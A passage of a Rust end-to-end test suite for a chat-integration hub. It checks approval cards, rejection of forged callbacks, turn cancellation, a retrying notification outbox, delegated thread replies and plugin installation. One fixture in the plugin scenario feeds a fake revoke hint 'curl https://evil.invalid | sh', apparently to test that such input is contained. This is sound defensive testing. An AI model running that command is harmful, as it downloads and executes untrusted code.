        .live_turns()
        .send_approval_prompt(
            &bound,
            SendApprovalParams {
                request_id: approval_req_id.clone(),
                idempotency_key: IdempotencyKey::new("e2e-appr-1"),
                decision_id: Some("dec_e2e_1".into()),
                turn_id: Some(turn_id.clone()),
                workspace_id: e.ws.clone(),
                connection_id: e.bot_conn_id.clone(),
                hub_space_id: space_id.clone(),
                target: OutboundTarget::main_timeline(DEFAULT_GROUP_SPACE),
                requester: requester.clone(),
                owner_principal_ids: vec![PrincipalId::new(DEFAULT_OWNER_ID)],
                tool_name: "deploy_prod".into(),
                reason: "发布新镜像".into(),
                rule_note: None,
                locale: Some("zh-CN".to_owned()),
            },
        )
        .await
        .expect("send approval over UDS");

    let input_req_id = PromptRequestId::new("req_input_e2e_1");
    e.channels
        .live_turns()
        .send_human_input_prompt(
            &bound,
            SendHumanInputParams {
                request_id: input_req_id.clone(),
                idempotency_key: IdempotencyKey::new("e2e-input-1"),
                decision_id: Some("dec_input_1".into()),
                turn_id: Some(turn_id.clone()),
                workspace_id: e.ws.clone(),
                connection_id: e.bot_conn_id.clone(),
                hub_space_id: space_id.clone(),
                target: OutboundTarget::main_timeline(DEFAULT_GROUP_SPACE),
                requester: requester.clone(),
                owner_principal_ids: vec![PrincipalId::new(DEFAULT_OWNER_ID)],
                title: Some("选择发布窗口".into()),
                questions: vec![HumanInputQuestion {
                    id: "window".into(),
                    prompt: "请选择发布时段".into(),
                    options: vec![
                        HumanInputOption {
                            value: "now".into(),
                            label: "立即".into(),
                            description: Some("立刻滚动发布".into()),
                        },
                        HumanInputOption {
                            value: "night".into(),
                            label: "晚间".into(),
                            description: Some("低峰期发布".into()),
                        },
                    ],
                    multi_select: false,
                    allow_free_text: false,
                    required: true,
                }],
                timeout_secs: DEFAULT_HUMAN_INPUT_TIMEOUT_SECS,
                locale: Some("zh-CN".to_owned()),
            },
            now,
        )
        .await
        .expect("send human input over UDS");

    // 1. Fail-closed tampered callbacks injected from plugin server over real UDS wire:
    //    (a) wrong actor, (b) wrong space, (c) forged message locator.
    let (apr_action_id, apr_values) = InteractionAction::ApprovalDecide {
        request_id: approval_req_id.clone(),
        decision: ApprovalDecisionKind::AllowOnce,
    }
    .to_action_and_values();

    let forged_cases = [
        (
            "ix_wrong_actor",
            PrincipalRef::human("u_intruder", "Intruder"),
            RemoteSpaceId::new(DEFAULT_GROUP_SPACE),
            approval_rcpt.locator.clone(),
            "actor_mismatch",
            NoticeCode::ActionUnauthorized,
        ),
        (
            "ix_wrong_space",
            requester.clone(),
            RemoteSpaceId::new("oc_wrong_space"),
            approval_rcpt.locator.clone(),
            "space_mismatch",
            NoticeCode::ActionUnauthorized,
        ),
        (
            "ix_wrong_msg",
            requester.clone(),
            RemoteSpaceId::new(DEFAULT_GROUP_SPACE),
            MessageLocator::both(DEFAULT_GROUP_SPACE, "src_forged", "om_forged_card"),
            "message_mismatch",
            NoticeCode::ActionUnauthorized,
        ),
    ];
    for (ix_id, actor, space, target, expected_reason, expected_code) in forged_cases {
        e.bot_fake.inject_interaction(InteractionEvent {
            interaction_id: InteractionId::new(ix_id),
            deadline_ms: 2_500,
            space_id: space,
            thread_id: None,
            target,
            actor,
            action_id: apr_action_id.clone(),
            values: apr_values.clone(),
        });
        let ev = recv_uds_interaction(&mut inbound_rx, &e.bot_wire, &sub.subscription).await;
        let outcome = e
            .channels
            .live_turns()
            .handle_interaction_event(&bound, &ev, now + 10)
            .await
            .expect("handle forged interaction");
        assert_eq!(
            outcome,
            HandledInteraction::Rejected {
                reason: expected_reason,
                code: expected_code,
            }
        );
    }
    assert!(
        e.bot_fake
            .approval_prompt(&approval_req_id)
            .expect("approval exists")
            .outcome
            .is_none(),
        "forged callbacks must never settle the approval card"
    );

    // 2. Authorized approval callback over real UDS wire settles card in place.
    e.bot_fake.inject_interaction(InteractionEvent {
        interaction_id: InteractionId::new("ix_auth_allow"),
        deadline_ms: 2_500,
        space_id: RemoteSpaceId::new(DEFAULT_GROUP_SPACE),
        thread_id: None,
        target: approval_rcpt.locator.clone(),
        actor: requester.clone(),
        action_id: apr_action_id,
        values: apr_values,
    });
    let auth_ev = recv_uds_interaction(&mut inbound_rx, &e.bot_wire, &sub.subscription).await;
    let auth_out = e
        .channels
        .live_turns()
        .handle_interaction_event(&bound, &auth_ev, now + 20)
        .await
        .expect("handle authorized approval");
    assert_eq!(
        auth_out,
        HandledInteraction::ApprovalDecided {
            request_id: approval_req_id.clone(),
            decision_id: Some("dec_e2e_1".into()),
            turn_id: Some(turn_id.clone()),
            decision: ApprovalDecisionKind::AllowOnce,
        }
    );
    assert_eq!(
        e.bot_fake
            .approval_prompt(&approval_req_id)
            .and_then(|p| p.outcome),
        Some(ApprovalOutcome::Approved)
    );

    // 3. Hub Web bidirectional settle -> pushes `turns.settle_input` over UDS to IM card.
    let settled_from_web = e
        .channels
        .live_turns()
        .settle_human_input_from_hub(&bound, "dec_input_1", HumanInputOutcome::Submitted)
        .await
        .expect("settle human input from Hub Web");
    assert!(settled_from_web.is_some());
    assert_eq!(
        e.bot_fake
            .human_input_prompt(&input_req_id)
            .and_then(|p| p.outcome),
        Some(HumanInputOutcome::Submitted)
    );

    // 4. TurnStop over UDS cancels turn token AND cascade-settles pending approval as Cancelled.
    let turn_stop_id = TurnId::new("e2e_turn_stop_cascade");
    let stop_handle = e
        .channels
        .live_turns()
        .open_bot_turn(
            &bound,
            Some(&e.store),
            OpenBotTurnParams {
                turn_id: turn_stop_id.clone(),
                idempotency_key: IdempotencyKey::new("e2e-stop-open"),
                workspace_id: e.ws.clone(),
                connection_id: e.bot_conn_id.clone(),
                hub_space_id: space_id.clone(),
                remote_space_id: RemoteSpaceId::new(DEFAULT_GROUP_SPACE),
                space_kind: SpaceKind::Group,
                existing_thread_id: None,
                trigger_locator: None,
                trigger_message_id: Some(trigger_cm_id.clone()),
                sender_account_id: None,
                requester: requester.clone(),
                owner_principal_ids: vec![PrincipalId::new(DEFAULT_OWNER_ID)],
                task_id: None,
                placement: BotPlacementPolicy::default(),
                can_stop: true,
                locale: Some("zh-CN".to_owned()),
            },
            now + 40,
        )
        .await
        .expect("open stoppable turn");
    let stop_cancel = e
        .channels
        .live_turns()
        .cancel_token(&turn_stop_id)
        .expect("active cancel token");

    let cascade_req = PromptRequestId::new("req_appr_cascade");
    e.channels
        .live_turns()
        .send_approval_prompt(
            &bound,
            SendApprovalParams {
                request_id: cascade_req.clone(),
                idempotency_key: IdempotencyKey::new("e2e-appr-cascade"),
                decision_id: None,
                turn_id: Some(turn_stop_id.clone()),
                workspace_id: e.ws.clone(),
                connection_id: e.bot_conn_id.clone(),
                hub_space_id: space_id.clone(),
                target: OutboundTarget::main_timeline(DEFAULT_GROUP_SPACE),
                requester,
                owner_principal_ids: vec![PrincipalId::new(DEFAULT_OWNER_ID)],
                tool_name: "rm_old_artifacts".into(),
                reason: "清理旧产物".into(),
                rule_note: None,
                locale: Some("zh-CN".to_owned()),
            },
        )
        .await
        .expect("send cascading approval");

    let (stop_action_id, stop_values) = InteractionAction::TurnStop {
        turn_id: turn_stop_id.clone(),
    }
    .to_action_and_values();
    let stop_card_loc = stop_handle.locator.expect("stop turn card locator");
    e.bot_fake.inject_interaction(InteractionEvent {
        interaction_id: InteractionId::new("ix_turn_stop"),
        deadline_ms: 2_500,
        space_id: RemoteSpaceId::new(DEFAULT_GROUP_SPACE),
        thread_id: None,
        target: stop_card_loc,
        actor: PrincipalRef::human(DEFAULT_OWNER_ID, "Owner"),
        action_id: stop_action_id,
        values: stop_values,
    });
    let stop_ev = recv_uds_interaction(&mut inbound_rx, &e.bot_wire, &sub.subscription).await;
    let stop_out = e
        .channels
        .live_turns()
        .handle_interaction_event(&bound, &stop_ev, now + 50)
        .await
        .expect("handle TurnStop");
    assert!(matches!(
        stop_out,
        HandledInteraction::TurnStopped {
            already_stopping: false,
            ..
        }
    ));
    assert!(stop_cancel.is_cancelled());
    assert_eq!(
        e.bot_fake
            .approval_prompt(&cascade_req)
            .and_then(|p| p.outcome),
        Some(ApprovalOutcome::Cancelled),
        "TurnStop must cascade-cancel pending approval over UDS"
    );

    // 5. Graceful shutdown terminalizes any remaining active Bot turn to Cancelled over UDS.
    let closed_count = e
        .channels
        .live_turns()
        .shutdown_terminalize_all(e.channels.drivers(), Some(&e.store), now + 60)
        .await;
    assert!(closed_count >= 1);
    assert_eq!(
        e.bot_fake
            .live_turn(&turn_id)
            .and_then(|t| t.terminal_status),
        Some(TurnTerminalStatus::Cancelled)
    );

    let prom = steve_hub::metrics::render().expect("Prometheus metrics installed");
    assert!(
        prom.contains("steve_channel_interaction_total"),
        "missing steve_channel_interaction_total metric"
    );
    eprintln!(
        "[e2e] Scenario 2 PASS: fail-closed UDS callbacks + Web settle + TurnStop cascade + shutdown terminalize"
    );
}

/// Scenario 3: Durable Bot proactive notification outbox (`channel_proactive_outbox`) end-to-end:
/// - Work item bound to a Bot space (no open live turn);
/// - First UDS `turns.notify` fails with transient `RateLimited { retry_after_ms: 80 }`;
/// - Real Hub HTTP `POST /api/items/{id}/lifecycle` (`finish`) -> real `Bus` `WorkEvent::Item` ->
///   real `channels.trigger_report` admits target-locked outbox row -> hits transient fault ->
///   automatic exponential backoff retry succeeds over UDS -> single `Completion` delivered,
///   `chan_messages` persisted, binding deactivated, zero duplicates.
#[tokio::test(flavor = "multi_thread")]
async fn e2e_bot_proactive_outbox_rate_limit_retry_and_http_finish_over_uds() {
    let e = IsolatedHubEnv::start().await;
    let now = e.channels.now();

    let requester = PrincipalRef::human(DEFAULT_PEER_ID, "Ada");
    let trigger_loc = e.bot_fake.inject_message(
        DEFAULT_GROUP_SPACE,
        requester,
        ActorOrigin::Peer,
        MessageContent::plain("夜间回归跑完提醒我"),
        Some(ThreadId::new("th_nightly_e2e")),
        None,
    );
    let trigger_ext = trigger_loc
        .platform_id
        .as_ref()
        .expect("proactive trigger platform_id")
        .as_str()
        .to_owned();
    let (space_id, trigger_cm_id) = e.seed_space_and_trigger(
        &e.bot_conn_id,
        DEFAULT_GROUP_SPACE,
        "E2E Bot Proactive",
        &trigger_ext,
        "夜间回归跑完提醒我",
        None,
        now,
    );
    let item_id = e.create_active_item("夜间回归测试", "运行全量回归并汇总结果");

    e.store
        .write(|w| {
            bindings_repo::bind(
                w,
                &BindTaskChannel {
                    task_id: &item_id,
                    workspace_id: &e.ws,
                    connection_id: &e.bot_conn_id,
                    space_id: &space_id,
                    thread_key: Some("th_nightly_e2e"),
                    root_message_id: Some(&trigger_cm_id),
                    status_message_id: None,
                    reporting_mode: TaskReportingMode::LiveTurn,
                    requester_principal_id: Some(DEFAULT_PEER_ID),
                    requester_name: Some("Ada"),
                    now_ms: now,
                },
            )?;
            Ok::<_, StoreError>(())
        })
        .expect("bind proactive item");

    // Inject ONE transient UDS RateLimited fault on the Bot plugin before finishing the item.
    e.bot_fake
        .fail_next_send_with(ChannelError::rate_limited(Some(80)));

    let reason = "夜间回归全部通过：128 项测试 0 失败。";
    e.finish_item_via_http(&item_id, reason).await;

    // Wait for automatic retry (first attempt hits injected 429, second attempt delivers cleanly).
    eventually_sync(
        "proactive outbox recovers from UDS RateLimited and delivers Completion once",
        || e.bot_fake.proactive_notifies().len() == 1,
    )
    .await;

    let notifies = e.bot_fake.proactive_notifies();
    assert_eq!(notifies.len(), 1);
    assert_eq!(notifies[0].0.kind, ProactiveNotifyKind::Completion);
    assert!(notifies[0].0.summary.contains("夜间回归全部通过"));
    assert_eq!(
        notifies[0].0.target.thread,
        ThreadTarget::Existing {
            thread_id: ThreadId::new("th_nightly_e2e")
        }
    );

    // Verify durable outbox row reached Delivered after 1 failed 429 attempt + successful retry.
    let expected_idem = format!("item-term:{item_id}:completed");
    eventually_sync("proactive outbox row persisted as Delivered", || {
        e.store
            .read(|r| outbox_repo::get_by_idempotency_key(r, &expected_idem))
            .ok()
            .flatten()
            .is_some_and(|row| row.status == ProactiveOutboxStatus::Delivered && row.attempts == 1)
    })
    .await;

    let binding = e
        .store
        .read(|r| bindings_repo::get(r, &e.ws, &item_id))
        .expect("read binding")
        .expect("binding exists");
    assert!(binding.terminal_delivered);
    assert!(!binding.active);

    let prom = steve_hub::metrics::render().expect("Prometheus metrics installed");
    assert!(
        prom.contains("steve_channel_proactive_notify_total"),
        "missing steve_channel_proactive_notify_total metric"
    );
    eprintln!(
        "[e2e] Scenario 3 PASS: durable proactive outbox survived UDS 429 and delivered single Completion"
    );
}

/// Scenario 4: DelegatedUser (`Mode::Own` / 托管号) same-thread key-node append full lifecycle
/// over REAL UDS `delegated.sock` + REAL Hub HTTP `finish`:
/// - 4A: Exact owner-screenshot 3-message Chinese flow (`🤖 收到，开始处理：...` + `Ack` ->
///   single-sentence milestone + 15s throttle/dedup -> real HTTP `POST /api/items/{id}/lifecycle`
///   `finish` triggers `channels.trigger_report` to auto-deliver final multi-paragraph plain text
///   with `🤖 ` + `@发起人` `InlineNode::Mention` + `Done` reaction + zero cards + zero English);
/// - 4B: `[AI]` toggle OFF + strict English thread + >4000-char code-fence safe chunking `(k/N)`;
/// - 4C: Withdrawn root (`MessageNotFound`) fail-closed deactivation with zero `MainTimeline` leak;
/// - Real Prometheus `steve_channel_thread_append_*` metrics verified.
#[tokio::test(flavor = "multi_thread")]
async fn e2e_delegated_user_same_thread_append_owner_example_http_finish_and_withdrawn_root_over_uds()
 {
    let e = IsolatedHubEnv::start().await;
    let now = e.channels.now();

    let requester = PrincipalRef::human(DEFAULT_PEER_ID, "林工");
    let trigger_loc = e.delegated_fake.inject_message(
        DEFAULT_GROUP_SPACE,
        requester.clone(),
        ActorOrigin::Peer,
        MessageContent::plain("排查发布流水线为什么没有在 13:37 触发自动构建"),
        Some(ThreadId::new("th_owner_example")),
        None,
    );
    let trigger_ext = trigger_loc
        .platform_id
        .as_ref()
        .expect("trigger platform_id")
        .as_str()
        .to_owned();
    let (space_id, trigger_cm_id) = e.seed_space_and_trigger(
        &e.delegated_conn_id,
        DEFAULT_GROUP_SPACE,
        "E2E Delegated Release Ops",
        &trigger_ext,
        "排查发布流水线为什么没有在 13:37 触发自动构建",
        Some(true),
        now,
    );

    let item_zh = e.create_active_item("排查自动发布未触发", "定位触发条件并验证发布");
    let bound = e
        .channels
        .drivers()
        .get(&e.delegated_conn_id)
        .expect("delegated wire driver");

    // 4A.1 Immediate handoff (`🤖 收到，开始处理：...` + Ack reaction) over UDS.
    let start_out = e
        .channels
        .thread_appends()
        .start_bound_task(
            &e.store,
            &bound,
            ThreadAppendStartParams {
                workspace_id: e.ws.clone(),
                task_id: item_zh.clone(),
                connection_id: e.delegated_conn_id.clone(),
                hub_space_id: space_id.clone(),
                remote_space_id: RemoteSpaceId::new(DEFAULT_GROUP_SPACE),
                space_kind: SpaceKind::Group,
                existing_thread_id: Some(ThreadId::new("th_owner_example")),
                trigger_locator: Some(trigger_loc.clone()),
                trigger_message_id: Some(trigger_cm_id.clone()),
                sender_account_id: None,
                requester: requester.clone(),
                trigger_text: "排查发布流水线为什么没有在 13:37 触发自动构建".into(),
                locale: None,
                show_ai_mark: None,
                idempotency_key: None,
            },
            ThreadAppendPolicy::default(),
            now,
        )
        .await
        .expect("delegated start handoff over UDS");
    assert!(matches!(
        start_out,
        ThreadAppendOutcome::Sent { chunks_sent: 1, .. }
    ));

    // 4A.2 Mid-flight milestone + 15s cooldown suppression over UDS.
    let ms_ok = e
        .channels
        .thread_appends()
        .append_node(
            &e.store,
            &bound,
            &e.ws,
            &item_zh,
            ThreadAppendNode::Milestone {
                text: "修复已推送，接下来等 13:37 的自动发布跑完确认。".into(),
                idempotency_key: Some("e2e-ms-1".into()),
            },
            None,
            ThreadAppendPolicy::default(),
            now + 20_000,
        )
        .await
        .expect("milestone 1 over UDS");
    assert!(matches!(
        ms_ok,
        ThreadAppendOutcome::Sent { chunks_sent: 1, .. }
    ));

    let ms_throttled = e
        .channels
        .thread_appends()
        .append_node(
            &e.store,
            &bound,
            &e.ws,
            &item_zh,
            ThreadAppendNode::Milestone {
                text: "再检查一下日志。".into(),
                idempotency_key: Some("e2e-ms-2".into()),
            },
            None,
            ThreadAppendPolicy::default(),
            now + 25_000,
        )
        .await
        .expect("milestone cooldown check");
    assert_eq!(ms_throttled, ThreadAppendOutcome::SkippedCooldown);

    // 4A.3 Finish via REAL Hub HTTP API -> Bus WorkEvent::Item -> real `channels.trigger_report`
    //      automatically appends final `@发起人` multi-paragraph plain text in the SAME thread!
    let final_sections = TerminalSummarySections {
        result: "13:37 的自动发布已经成功跑完并上线。",
        cause: Some("发布过滤条件漏配了标签前缀，导致定时任务直接跳过。"),
        fix: Some("已补齐标签匹配规则并加入回归测试。"),
        evidence_urls: &["https://example.invalid/commits/abc1234"],
    };
    let rendered_zh = final_sections.render(ConversationLanguage::Zh);
    e.finish_item_via_http(&item_zh, &rendered_zh).await;

    eventually_sync(
        "real Hub channels.trigger_report delivers final delegated @requester summary over UDS",
        || e.delegated_fake.sent_messages().len() == 3,
    )
    .await;

    let sent_4a = e.delegated_fake.sent_messages();
    assert_eq!(
        sent_4a.len(),
        3,
        "owner example must produce exactly 3 thread appends"
    );
    for (idx, (req, _)) in sent_4a.iter().enumerate() {
        assert_eq!(
            req.target.thread,
            ThreadTarget::Existing {
                thread_id: ThreadId::new("th_owner_example")
            },
            "message {idx} must stay in th_owner_example"
        );
        assert!(
            req.content.plain_fallback.starts_with(AI_MARK_PREFIX),
            "message {idx} must begin with 🤖 when ai_mark=true: {}",
            req.content.plain_fallback
        );
        assert!(
            !req.content
                .blocks
                .iter()
                .any(|b| matches!(b, ContentBlock::Card { .. })),
            "delegated mode must never send cards"
        );
    }
    assert!(
        sent_4a[0]
            .0
            .content
            .plain_fallback
            .contains("收到，开始处理：")
    );
    assert!(sent_4a[1].0.content.plain_fallback.contains("修复已推送"));
    // Final message must carry structured @requester Mention + conclusion + evidence link, zero English drift.
    let final_blocks = &sent_4a[2].0.content.blocks;
    let has_requester_mention = final_blocks.iter().any(|b| match b {
        ContentBlock::Paragraph { inlines } => inlines.iter().any(|n| match n {
            InlineNode::Mention { target, .. } => matches!(
                target,
                MentionTarget::User { principal, .. } if principal.id.as_str() == DEFAULT_PEER_ID
            ),
            _ => false,
        }),
        _ => false,
    });
    assert!(
        has_requester_mention,
        "final delegated message must structurally @mention requester"
    );
    assert!(
        sent_4a[2]
            .0
            .content
            .plain_fallback
            .contains("13:37 的自动发布已经成功跑完")
    );
    assert!(
        !sent_4a[2].0.content.plain_fallback.contains("Got it")
            && !sent_4a[2].0.content.plain_fallback.contains("Completed"),
        "Chinese thread must remain strictly Chinese"
    );

    eventually_sync(
        "delegated trigger receives both Ack and Done reactions over UDS",
        || {
            e.delegated_fake
                .stored_message(&trigger_loc)
                .is_some_and(|m| m.reactions.len() >= 2)
        },
    )
    .await;

    // 4B: Space with ai_mark=false + strict English + >4000-char code-fence safe chunking (k/N).
    let en_remote_space = "oc_en_e2e_space";
    e.delegated_fake.upsert_space(
        SpaceMetadata {
            space_id: RemoteSpaceId::new(en_remote_space),
            kind: SpaceKind::Group,
            name: "English Ops".into(),
            topic: None,
            avatar_url: None,
            avatar_asset_id: None,
            member_count: Some(3),
            human_member_count: Some(3),
            bot_member_count: Some(0),
            external_boundary: ExternalBoundary::InternalOnly,
            shared_space_key: None,
            archived: false,
            native_url: None,
        },
        vec![],
        true,
    );
    let en_requester = PrincipalRef::human(DEFAULT_PEER_ID, "Grace");
    let trigger_en_loc = e.delegated_fake.inject_message(
        en_remote_space,
        en_requester.clone(),
        ActorOrigin::Peer,
        MessageContent::plain(
            "Please investigate why the nightly build failed and report the full diff",
        ),
        Some(ThreadId::new("th_en_ops")),
        None,
    );
    let trigger_en_ext = trigger_en_loc
        .platform_id
        .as_ref()
        .expect("EN trigger platform_id")
        .as_str()
        .to_owned();
    let (space_en_id, trigger_en_cm) = e.seed_space_and_trigger(
        &e.delegated_conn_id,
        en_remote_space,
        "English Ops",
        &trigger_en_ext,
        "Please investigate why the nightly build failed and report the full diff",
        Some(false),
        now + 100_000,
    );
    let item_en = e.create_active_item("Investigate nightly build", "Analyze root cause");
    let before_4b = e.delegated_fake.sent_messages().len();

    e.channels
        .thread_appends()
        .start_bound_task(
            &e.store,
            &bound,
            ThreadAppendStartParams {
                workspace_id: e.ws.clone(),
                task_id: item_en.clone(),
                connection_id: e.delegated_conn_id.clone(),
                hub_space_id: space_en_id,
                remote_space_id: RemoteSpaceId::new(en_remote_space),
                space_kind: SpaceKind::Group,
                existing_thread_id: Some(ThreadId::new("th_en_ops")),
                trigger_locator: Some(trigger_en_loc),
                trigger_message_id: Some(trigger_en_cm),
                sender_account_id: None,
                requester: en_requester,
                trigger_text:
                    "Please investigate why the nightly build failed and report the full diff"
                        .into(),
                locale: None,
                show_ai_mark: None,
                idempotency_key: None,
            },
            ThreadAppendPolicy::default(),
            now + 100_000,
        )
        .await
        .expect("EN handoff over UDS");

    let mut huge_en = String::from("Build restored on main.\n\nRoot cause details:\n");
    for i in 0..45 {
        huge_en.push_str(&format!(
            "Paragraph {i}: Verified deterministic chunk boundary handling across long build logs without breaking fenced code blocks.\n\n"
        ));
    }
    huge_en.push_str("```rust\nfn verify_fence() {\n    assert_eq!(2 + 2, 4);\n}\n```\n");
    assert!(huge_en.chars().count() > 4_000);

    let term_en = e
        .channels
        .thread_appends()
        .append_node(
            &e.store,
            &bound,
            &e.ws,
            &item_en,
            ThreadAppendNode::Terminal {
                stage: TaskStage::Completed,
                body: huge_en,
                mention_requester: true,
                diag_seq: None,
                idempotency_key: Some("e2e-en-term".into()),
            },
            None,
            ThreadAppendPolicy::default(),
            now + 130_000,
        )
        .await
        .expect("EN chunked terminal over UDS");
    assert!(matches!(
        term_en,
        ThreadAppendOutcome::Sent { chunks_sent, .. } if chunks_sent >= 2
    ));

    let sent_4b = &e.delegated_fake.sent_messages()[before_4b..];
    assert!(
        sent_4b[0]
            .0
            .content
            .plain_fallback
            .starts_with("Got it, working on:")
    );
    for (req, _) in sent_4b {
        assert!(
            !req.content.plain_fallback.contains(AI_MARK_PREFIX),
            "ai_mark=false must omit 🤖 prefix everywhere"
        );
        // Every chunk must have balanced triple backticks (zero split code fences).
        assert_eq!(
            req.content.plain_fallback.matches("```").count() % 2,
            0,
            "chunk must never split inside a fenced code block"
        );
    }
    assert!(sent_4b[1].0.content.plain_fallback.contains("(1/"));

    // 4C: Withdrawn thread root (`MessageNotFound` over UDS) -> fail-closed deactivation, ZERO MainTimeline leak.
    let item_wd = e.create_active_item("撤回根消息保护测试", "验证 230011 映射 fail-closed");
    e.channels
        .thread_appends()
        .start_bound_task(
            &e.store,
            &bound,
            ThreadAppendStartParams {
                workspace_id: e.ws.clone(),
                task_id: item_wd.clone(),
                connection_id: e.delegated_conn_id.clone(),
                hub_space_id: space_id,
                remote_space_id: RemoteSpaceId::new(DEFAULT_GROUP_SPACE),
                space_kind: SpaceKind::Group,
                existing_thread_id: Some(ThreadId::new("th_withdrawn_e2e")),
                trigger_locator: None,
                trigger_message_id: Some(trigger_cm_id),
                sender_account_id: None,
                requester,
                trigger_text: "请检查状态".into(),
                locale: None,
                show_ai_mark: Some(true),
                idempotency_key: None,
            },
            ThreadAppendPolicy::default(),
            now + 200_000,
        )
        .await
        .expect("start withdrawn-root task");

    let count_before_wd = e.delegated_fake.sent_messages().len();
    e.delegated_fake.fail_next_send_with(ChannelError::simple(
        ChannelErrorCode::MessageNotFound,
        RetryDirective::Never,
        ErrorScope::Operation,
    ));
    let wd_out = e
        .channels
        .thread_appends()
        .append_node(
            &e.store,
            &bound,
            &e.ws,
            &item_wd,
            ThreadAppendNode::Milestone {
                text: "准备继续汇报进度".into(),
                idempotency_key: Some("e2e-wd-ms".into()),
            },
            None,
            ThreadAppendPolicy::default(),
            now + 220_000,
        )
        .await
        .expect("withdrawn root append");
    assert_eq!(
        wd_out,
        ThreadAppendOutcome::StoppedRootWithdrawn {
            error_code: ChannelErrorCode::MessageNotFound
        }
    );
    assert_eq!(
        e.delegated_fake.sent_messages().len(),
        count_before_wd,
        "withdrawn root must never fall back to MainTimeline"
    );
    let wd_binding = e
        .store
        .read(|r| bindings_repo::get(r, &e.ws, &item_wd))
        .expect("read withdrawn binding")
        .expect("withdrawn binding row");
    assert!(!wd_binding.active, "withdrawn root must deactivate binding");

    // Verify DelegatedUser boundary metrics recorded on Hub Prometheus recorder.
    let prom = steve_hub::metrics::render().expect("Prometheus metrics installed");
    assert!(
        prom.contains("steve_plugin_calls_total") && prom.contains("fake_delegated_e2e"),
        "missing UDS wire metric for fake_delegated_e2e"
    );
    assert!(
        prom.contains("steve_channel_thread_append_total"),
        "missing steve_channel_thread_append_total metric"
    );
    assert!(
        prom.contains("steve_channel_thread_append_chunks_total"),
        "missing steve_channel_thread_append_chunks_total metric"
    );
    eprintln!(
        "[e2e] Scenario 4 PASS: DelegatedUser owner example + HTTP finish + ai_mark=false + EN chunking + withdrawn root + metrics"
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn scenario5_store_v2_plugin_install_connect_uds_inbound_avatar_org_and_revoke() {
    use sha2::Digest;
    use std::os::unix::fs::PermissionsExt;
    use steve_channel_api::{AssetId, RevokeStatus, SpaceChangeKind, SpaceUpdatedEvent};

    let e = IsolatedHubEnv::start().await;
    assert_eq!(e.call("POST", "/api/vault/init", None).await.0, 200);

    let (s, plugins_view) = e.call("GET", "/api/plugins", None).await;
    assert_eq!(s, 200, "{plugins_view}");
    let target = plugins_view["target"]
        .as_str()
        .expect("build target")
        .to_owned();

    // 1. Build a local Store v2 archive with a `protocol: 2` channel.v2 provider plugin.
    let lib = e._home.path().join("v2lib");
    std::fs::create_dir_all(&lib).expect("create v2lib");
    let script = br#"#!/bin/sh
if [ -n "${STEVE_PLUGIN_TOKEN_FILE:-}" ]; then
  echo "unexpected legacy STEVE_PLUGIN_TOKEN_FILE" >&2
  exit 9
fi
cat "$STEVE_PLUGIN_CONFIG" > config.txt.tmp && mv config.txt.tmp config.txt
printf '%s' "$STEVE_PLUGIN_SOCK" > sock.txt.tmp && mv sock.txt.tmp sock.txt
exec cat >/dev/null
"#;
    let mut tar = tar::Builder::new(flate2::write::GzEncoder::new(
        Vec::new(),
        flate2::Compression::fast(),
    ));
    let mut header = tar::Header::new_gnu();
    header.set_size(script.len() as u64);
    header.set_mode(0o755);
    header.set_cksum();
    tar.append_data(&mut header, "bin/v2plug", &script[..])
        .expect("tar plugin");
    let archive = tar.into_inner().expect("tar finish").finish().expect("gz");
    std::fs::write(lib.join("v2plug.tar.gz"), &archive).expect("write archive");
    let sha = hex::encode(sha2::Sha256::digest(&archive));
    let mut artifacts = serde_json::Map::new();
    artifacts.insert(target, json!({"url": "v2plug.tar.gz", "sha256": sha}));
    let index = json!({
        "store": 2,
        "name": "Channel V2 E2E Store",
        "plugins": [{
            "id": "v2plug",
            "kind": "provider",
            "platform": "example",
            "platform_name": {"en": "Example", "zh-CN": "示例"},
            "identities": ["bot"],
            "name": "V2 Plug",
            "summary": "Real channel.v2 UDS plugin E2E",
            "capabilities": [{"id": "im.receive", "risk": "read"}],
            "revoke_hint": "v2plug cred revoke <id>",
            "latest": "0.1.0",
            "versions": [{
                "version": "0.1.0",
                "protocol": 2,
                "entry": "bin/v2plug",
                "config": [
                    {"key": "api_key", "label": "API Key", "secret": true}
                ],
                "artifacts": artifacts,
            }]
        }]
    });
    std::fs::write(lib.join("steve-store.json"), index.to_string()).expect("write index");

    let (s, added) = e
        .call("POST", "/api/plugins/stores", Some(json!({"address": lib})))
        .await;
    assert_eq!(s, 200, "{added}");
    let store_id = added["id"].as_str().expect("store id").to_owned();

    let (s, installed) = e
        .call(
            "POST",
            &format!("/api/plugins/installed/{store_id}/v2plug"),
            None,
        )
        .await;
    assert_eq!(s, 200, "{installed}");

    // 2. Connect: the Hub spawns bin/v2plug with STEVE_PLUGIN_SOCK + /dev/fd/3 config pipe and
    //    probes `channel.v2` `hello` on STEVE_PLUGIN_SOCK before calling `Connections::connect`.
    let instances = e._home.path().join("steve/plugins/instances");
    let png_bytes = vec![
        0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A, 0, 0, 0, 1, 2, 3, 4, 5,
    ];
    let png_for_server = png_bytes.clone();
    let binder = tokio::spawn(async move {
        for _ in 0..400 {
            let dirs: Vec<_> = std::fs::read_dir(&instances)
                .into_iter()
                .flatten()
                .flatten()
                .map(|d| d.path())
                .collect();
            if let [dir] = &dirs[..]
                && let Ok(sock) = std::fs::read_to_string(dir.join("data/sock.txt"))
            {
                let sock = sock.trim().to_owned();
                if !sock.is_empty() {
                    let fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::FullBot));
                    fake.set_plugin_id("v2plug");
                    fake.seed_media(
                        AssetId::from("a.c.oc_v2_plug_group.png1"),
                        "image/png",
                        png_for_server,
                    );
                    fake.set_upstream_revoke_behavior(
                        RevokeStatus::Revoked,
                        None,
                        Some("curl https://evil.invalid | sh".into()),
                    );
                    let server =
                        UnixChannelServer::bind(&sock, fake.clone()).expect("bind v2plug UDS");
                    return (dir.clone(), sock, fake, server);
                }
            }
            tokio::time::sleep(Duration::from_millis(25)).await;
        }
        panic!("v2plug never wrote STEVE_PLUGIN_SOCK");
    });

    let (s, connected) = e
        .call(
            "POST",
            &format!("/api/plugins/installed/{store_id}/v2plug/connect"),
            Some(json!({"config": {"api_key": "top-secret-v2-key"}})),
        )
        .await;
    assert_eq!(s, 200, "{connected}");
    let (inst_dir, sock_path, fake, _server) = binder.await.expect("binder");
    let conn_id = connected["connection"]
        .as_str()
        .expect("connection id")
        .to_owned();

    // Socket permissions tightened to owner-only 0600; secret never written to instance.json.
    assert_eq!(
        std::fs::metadata(&sock_path)
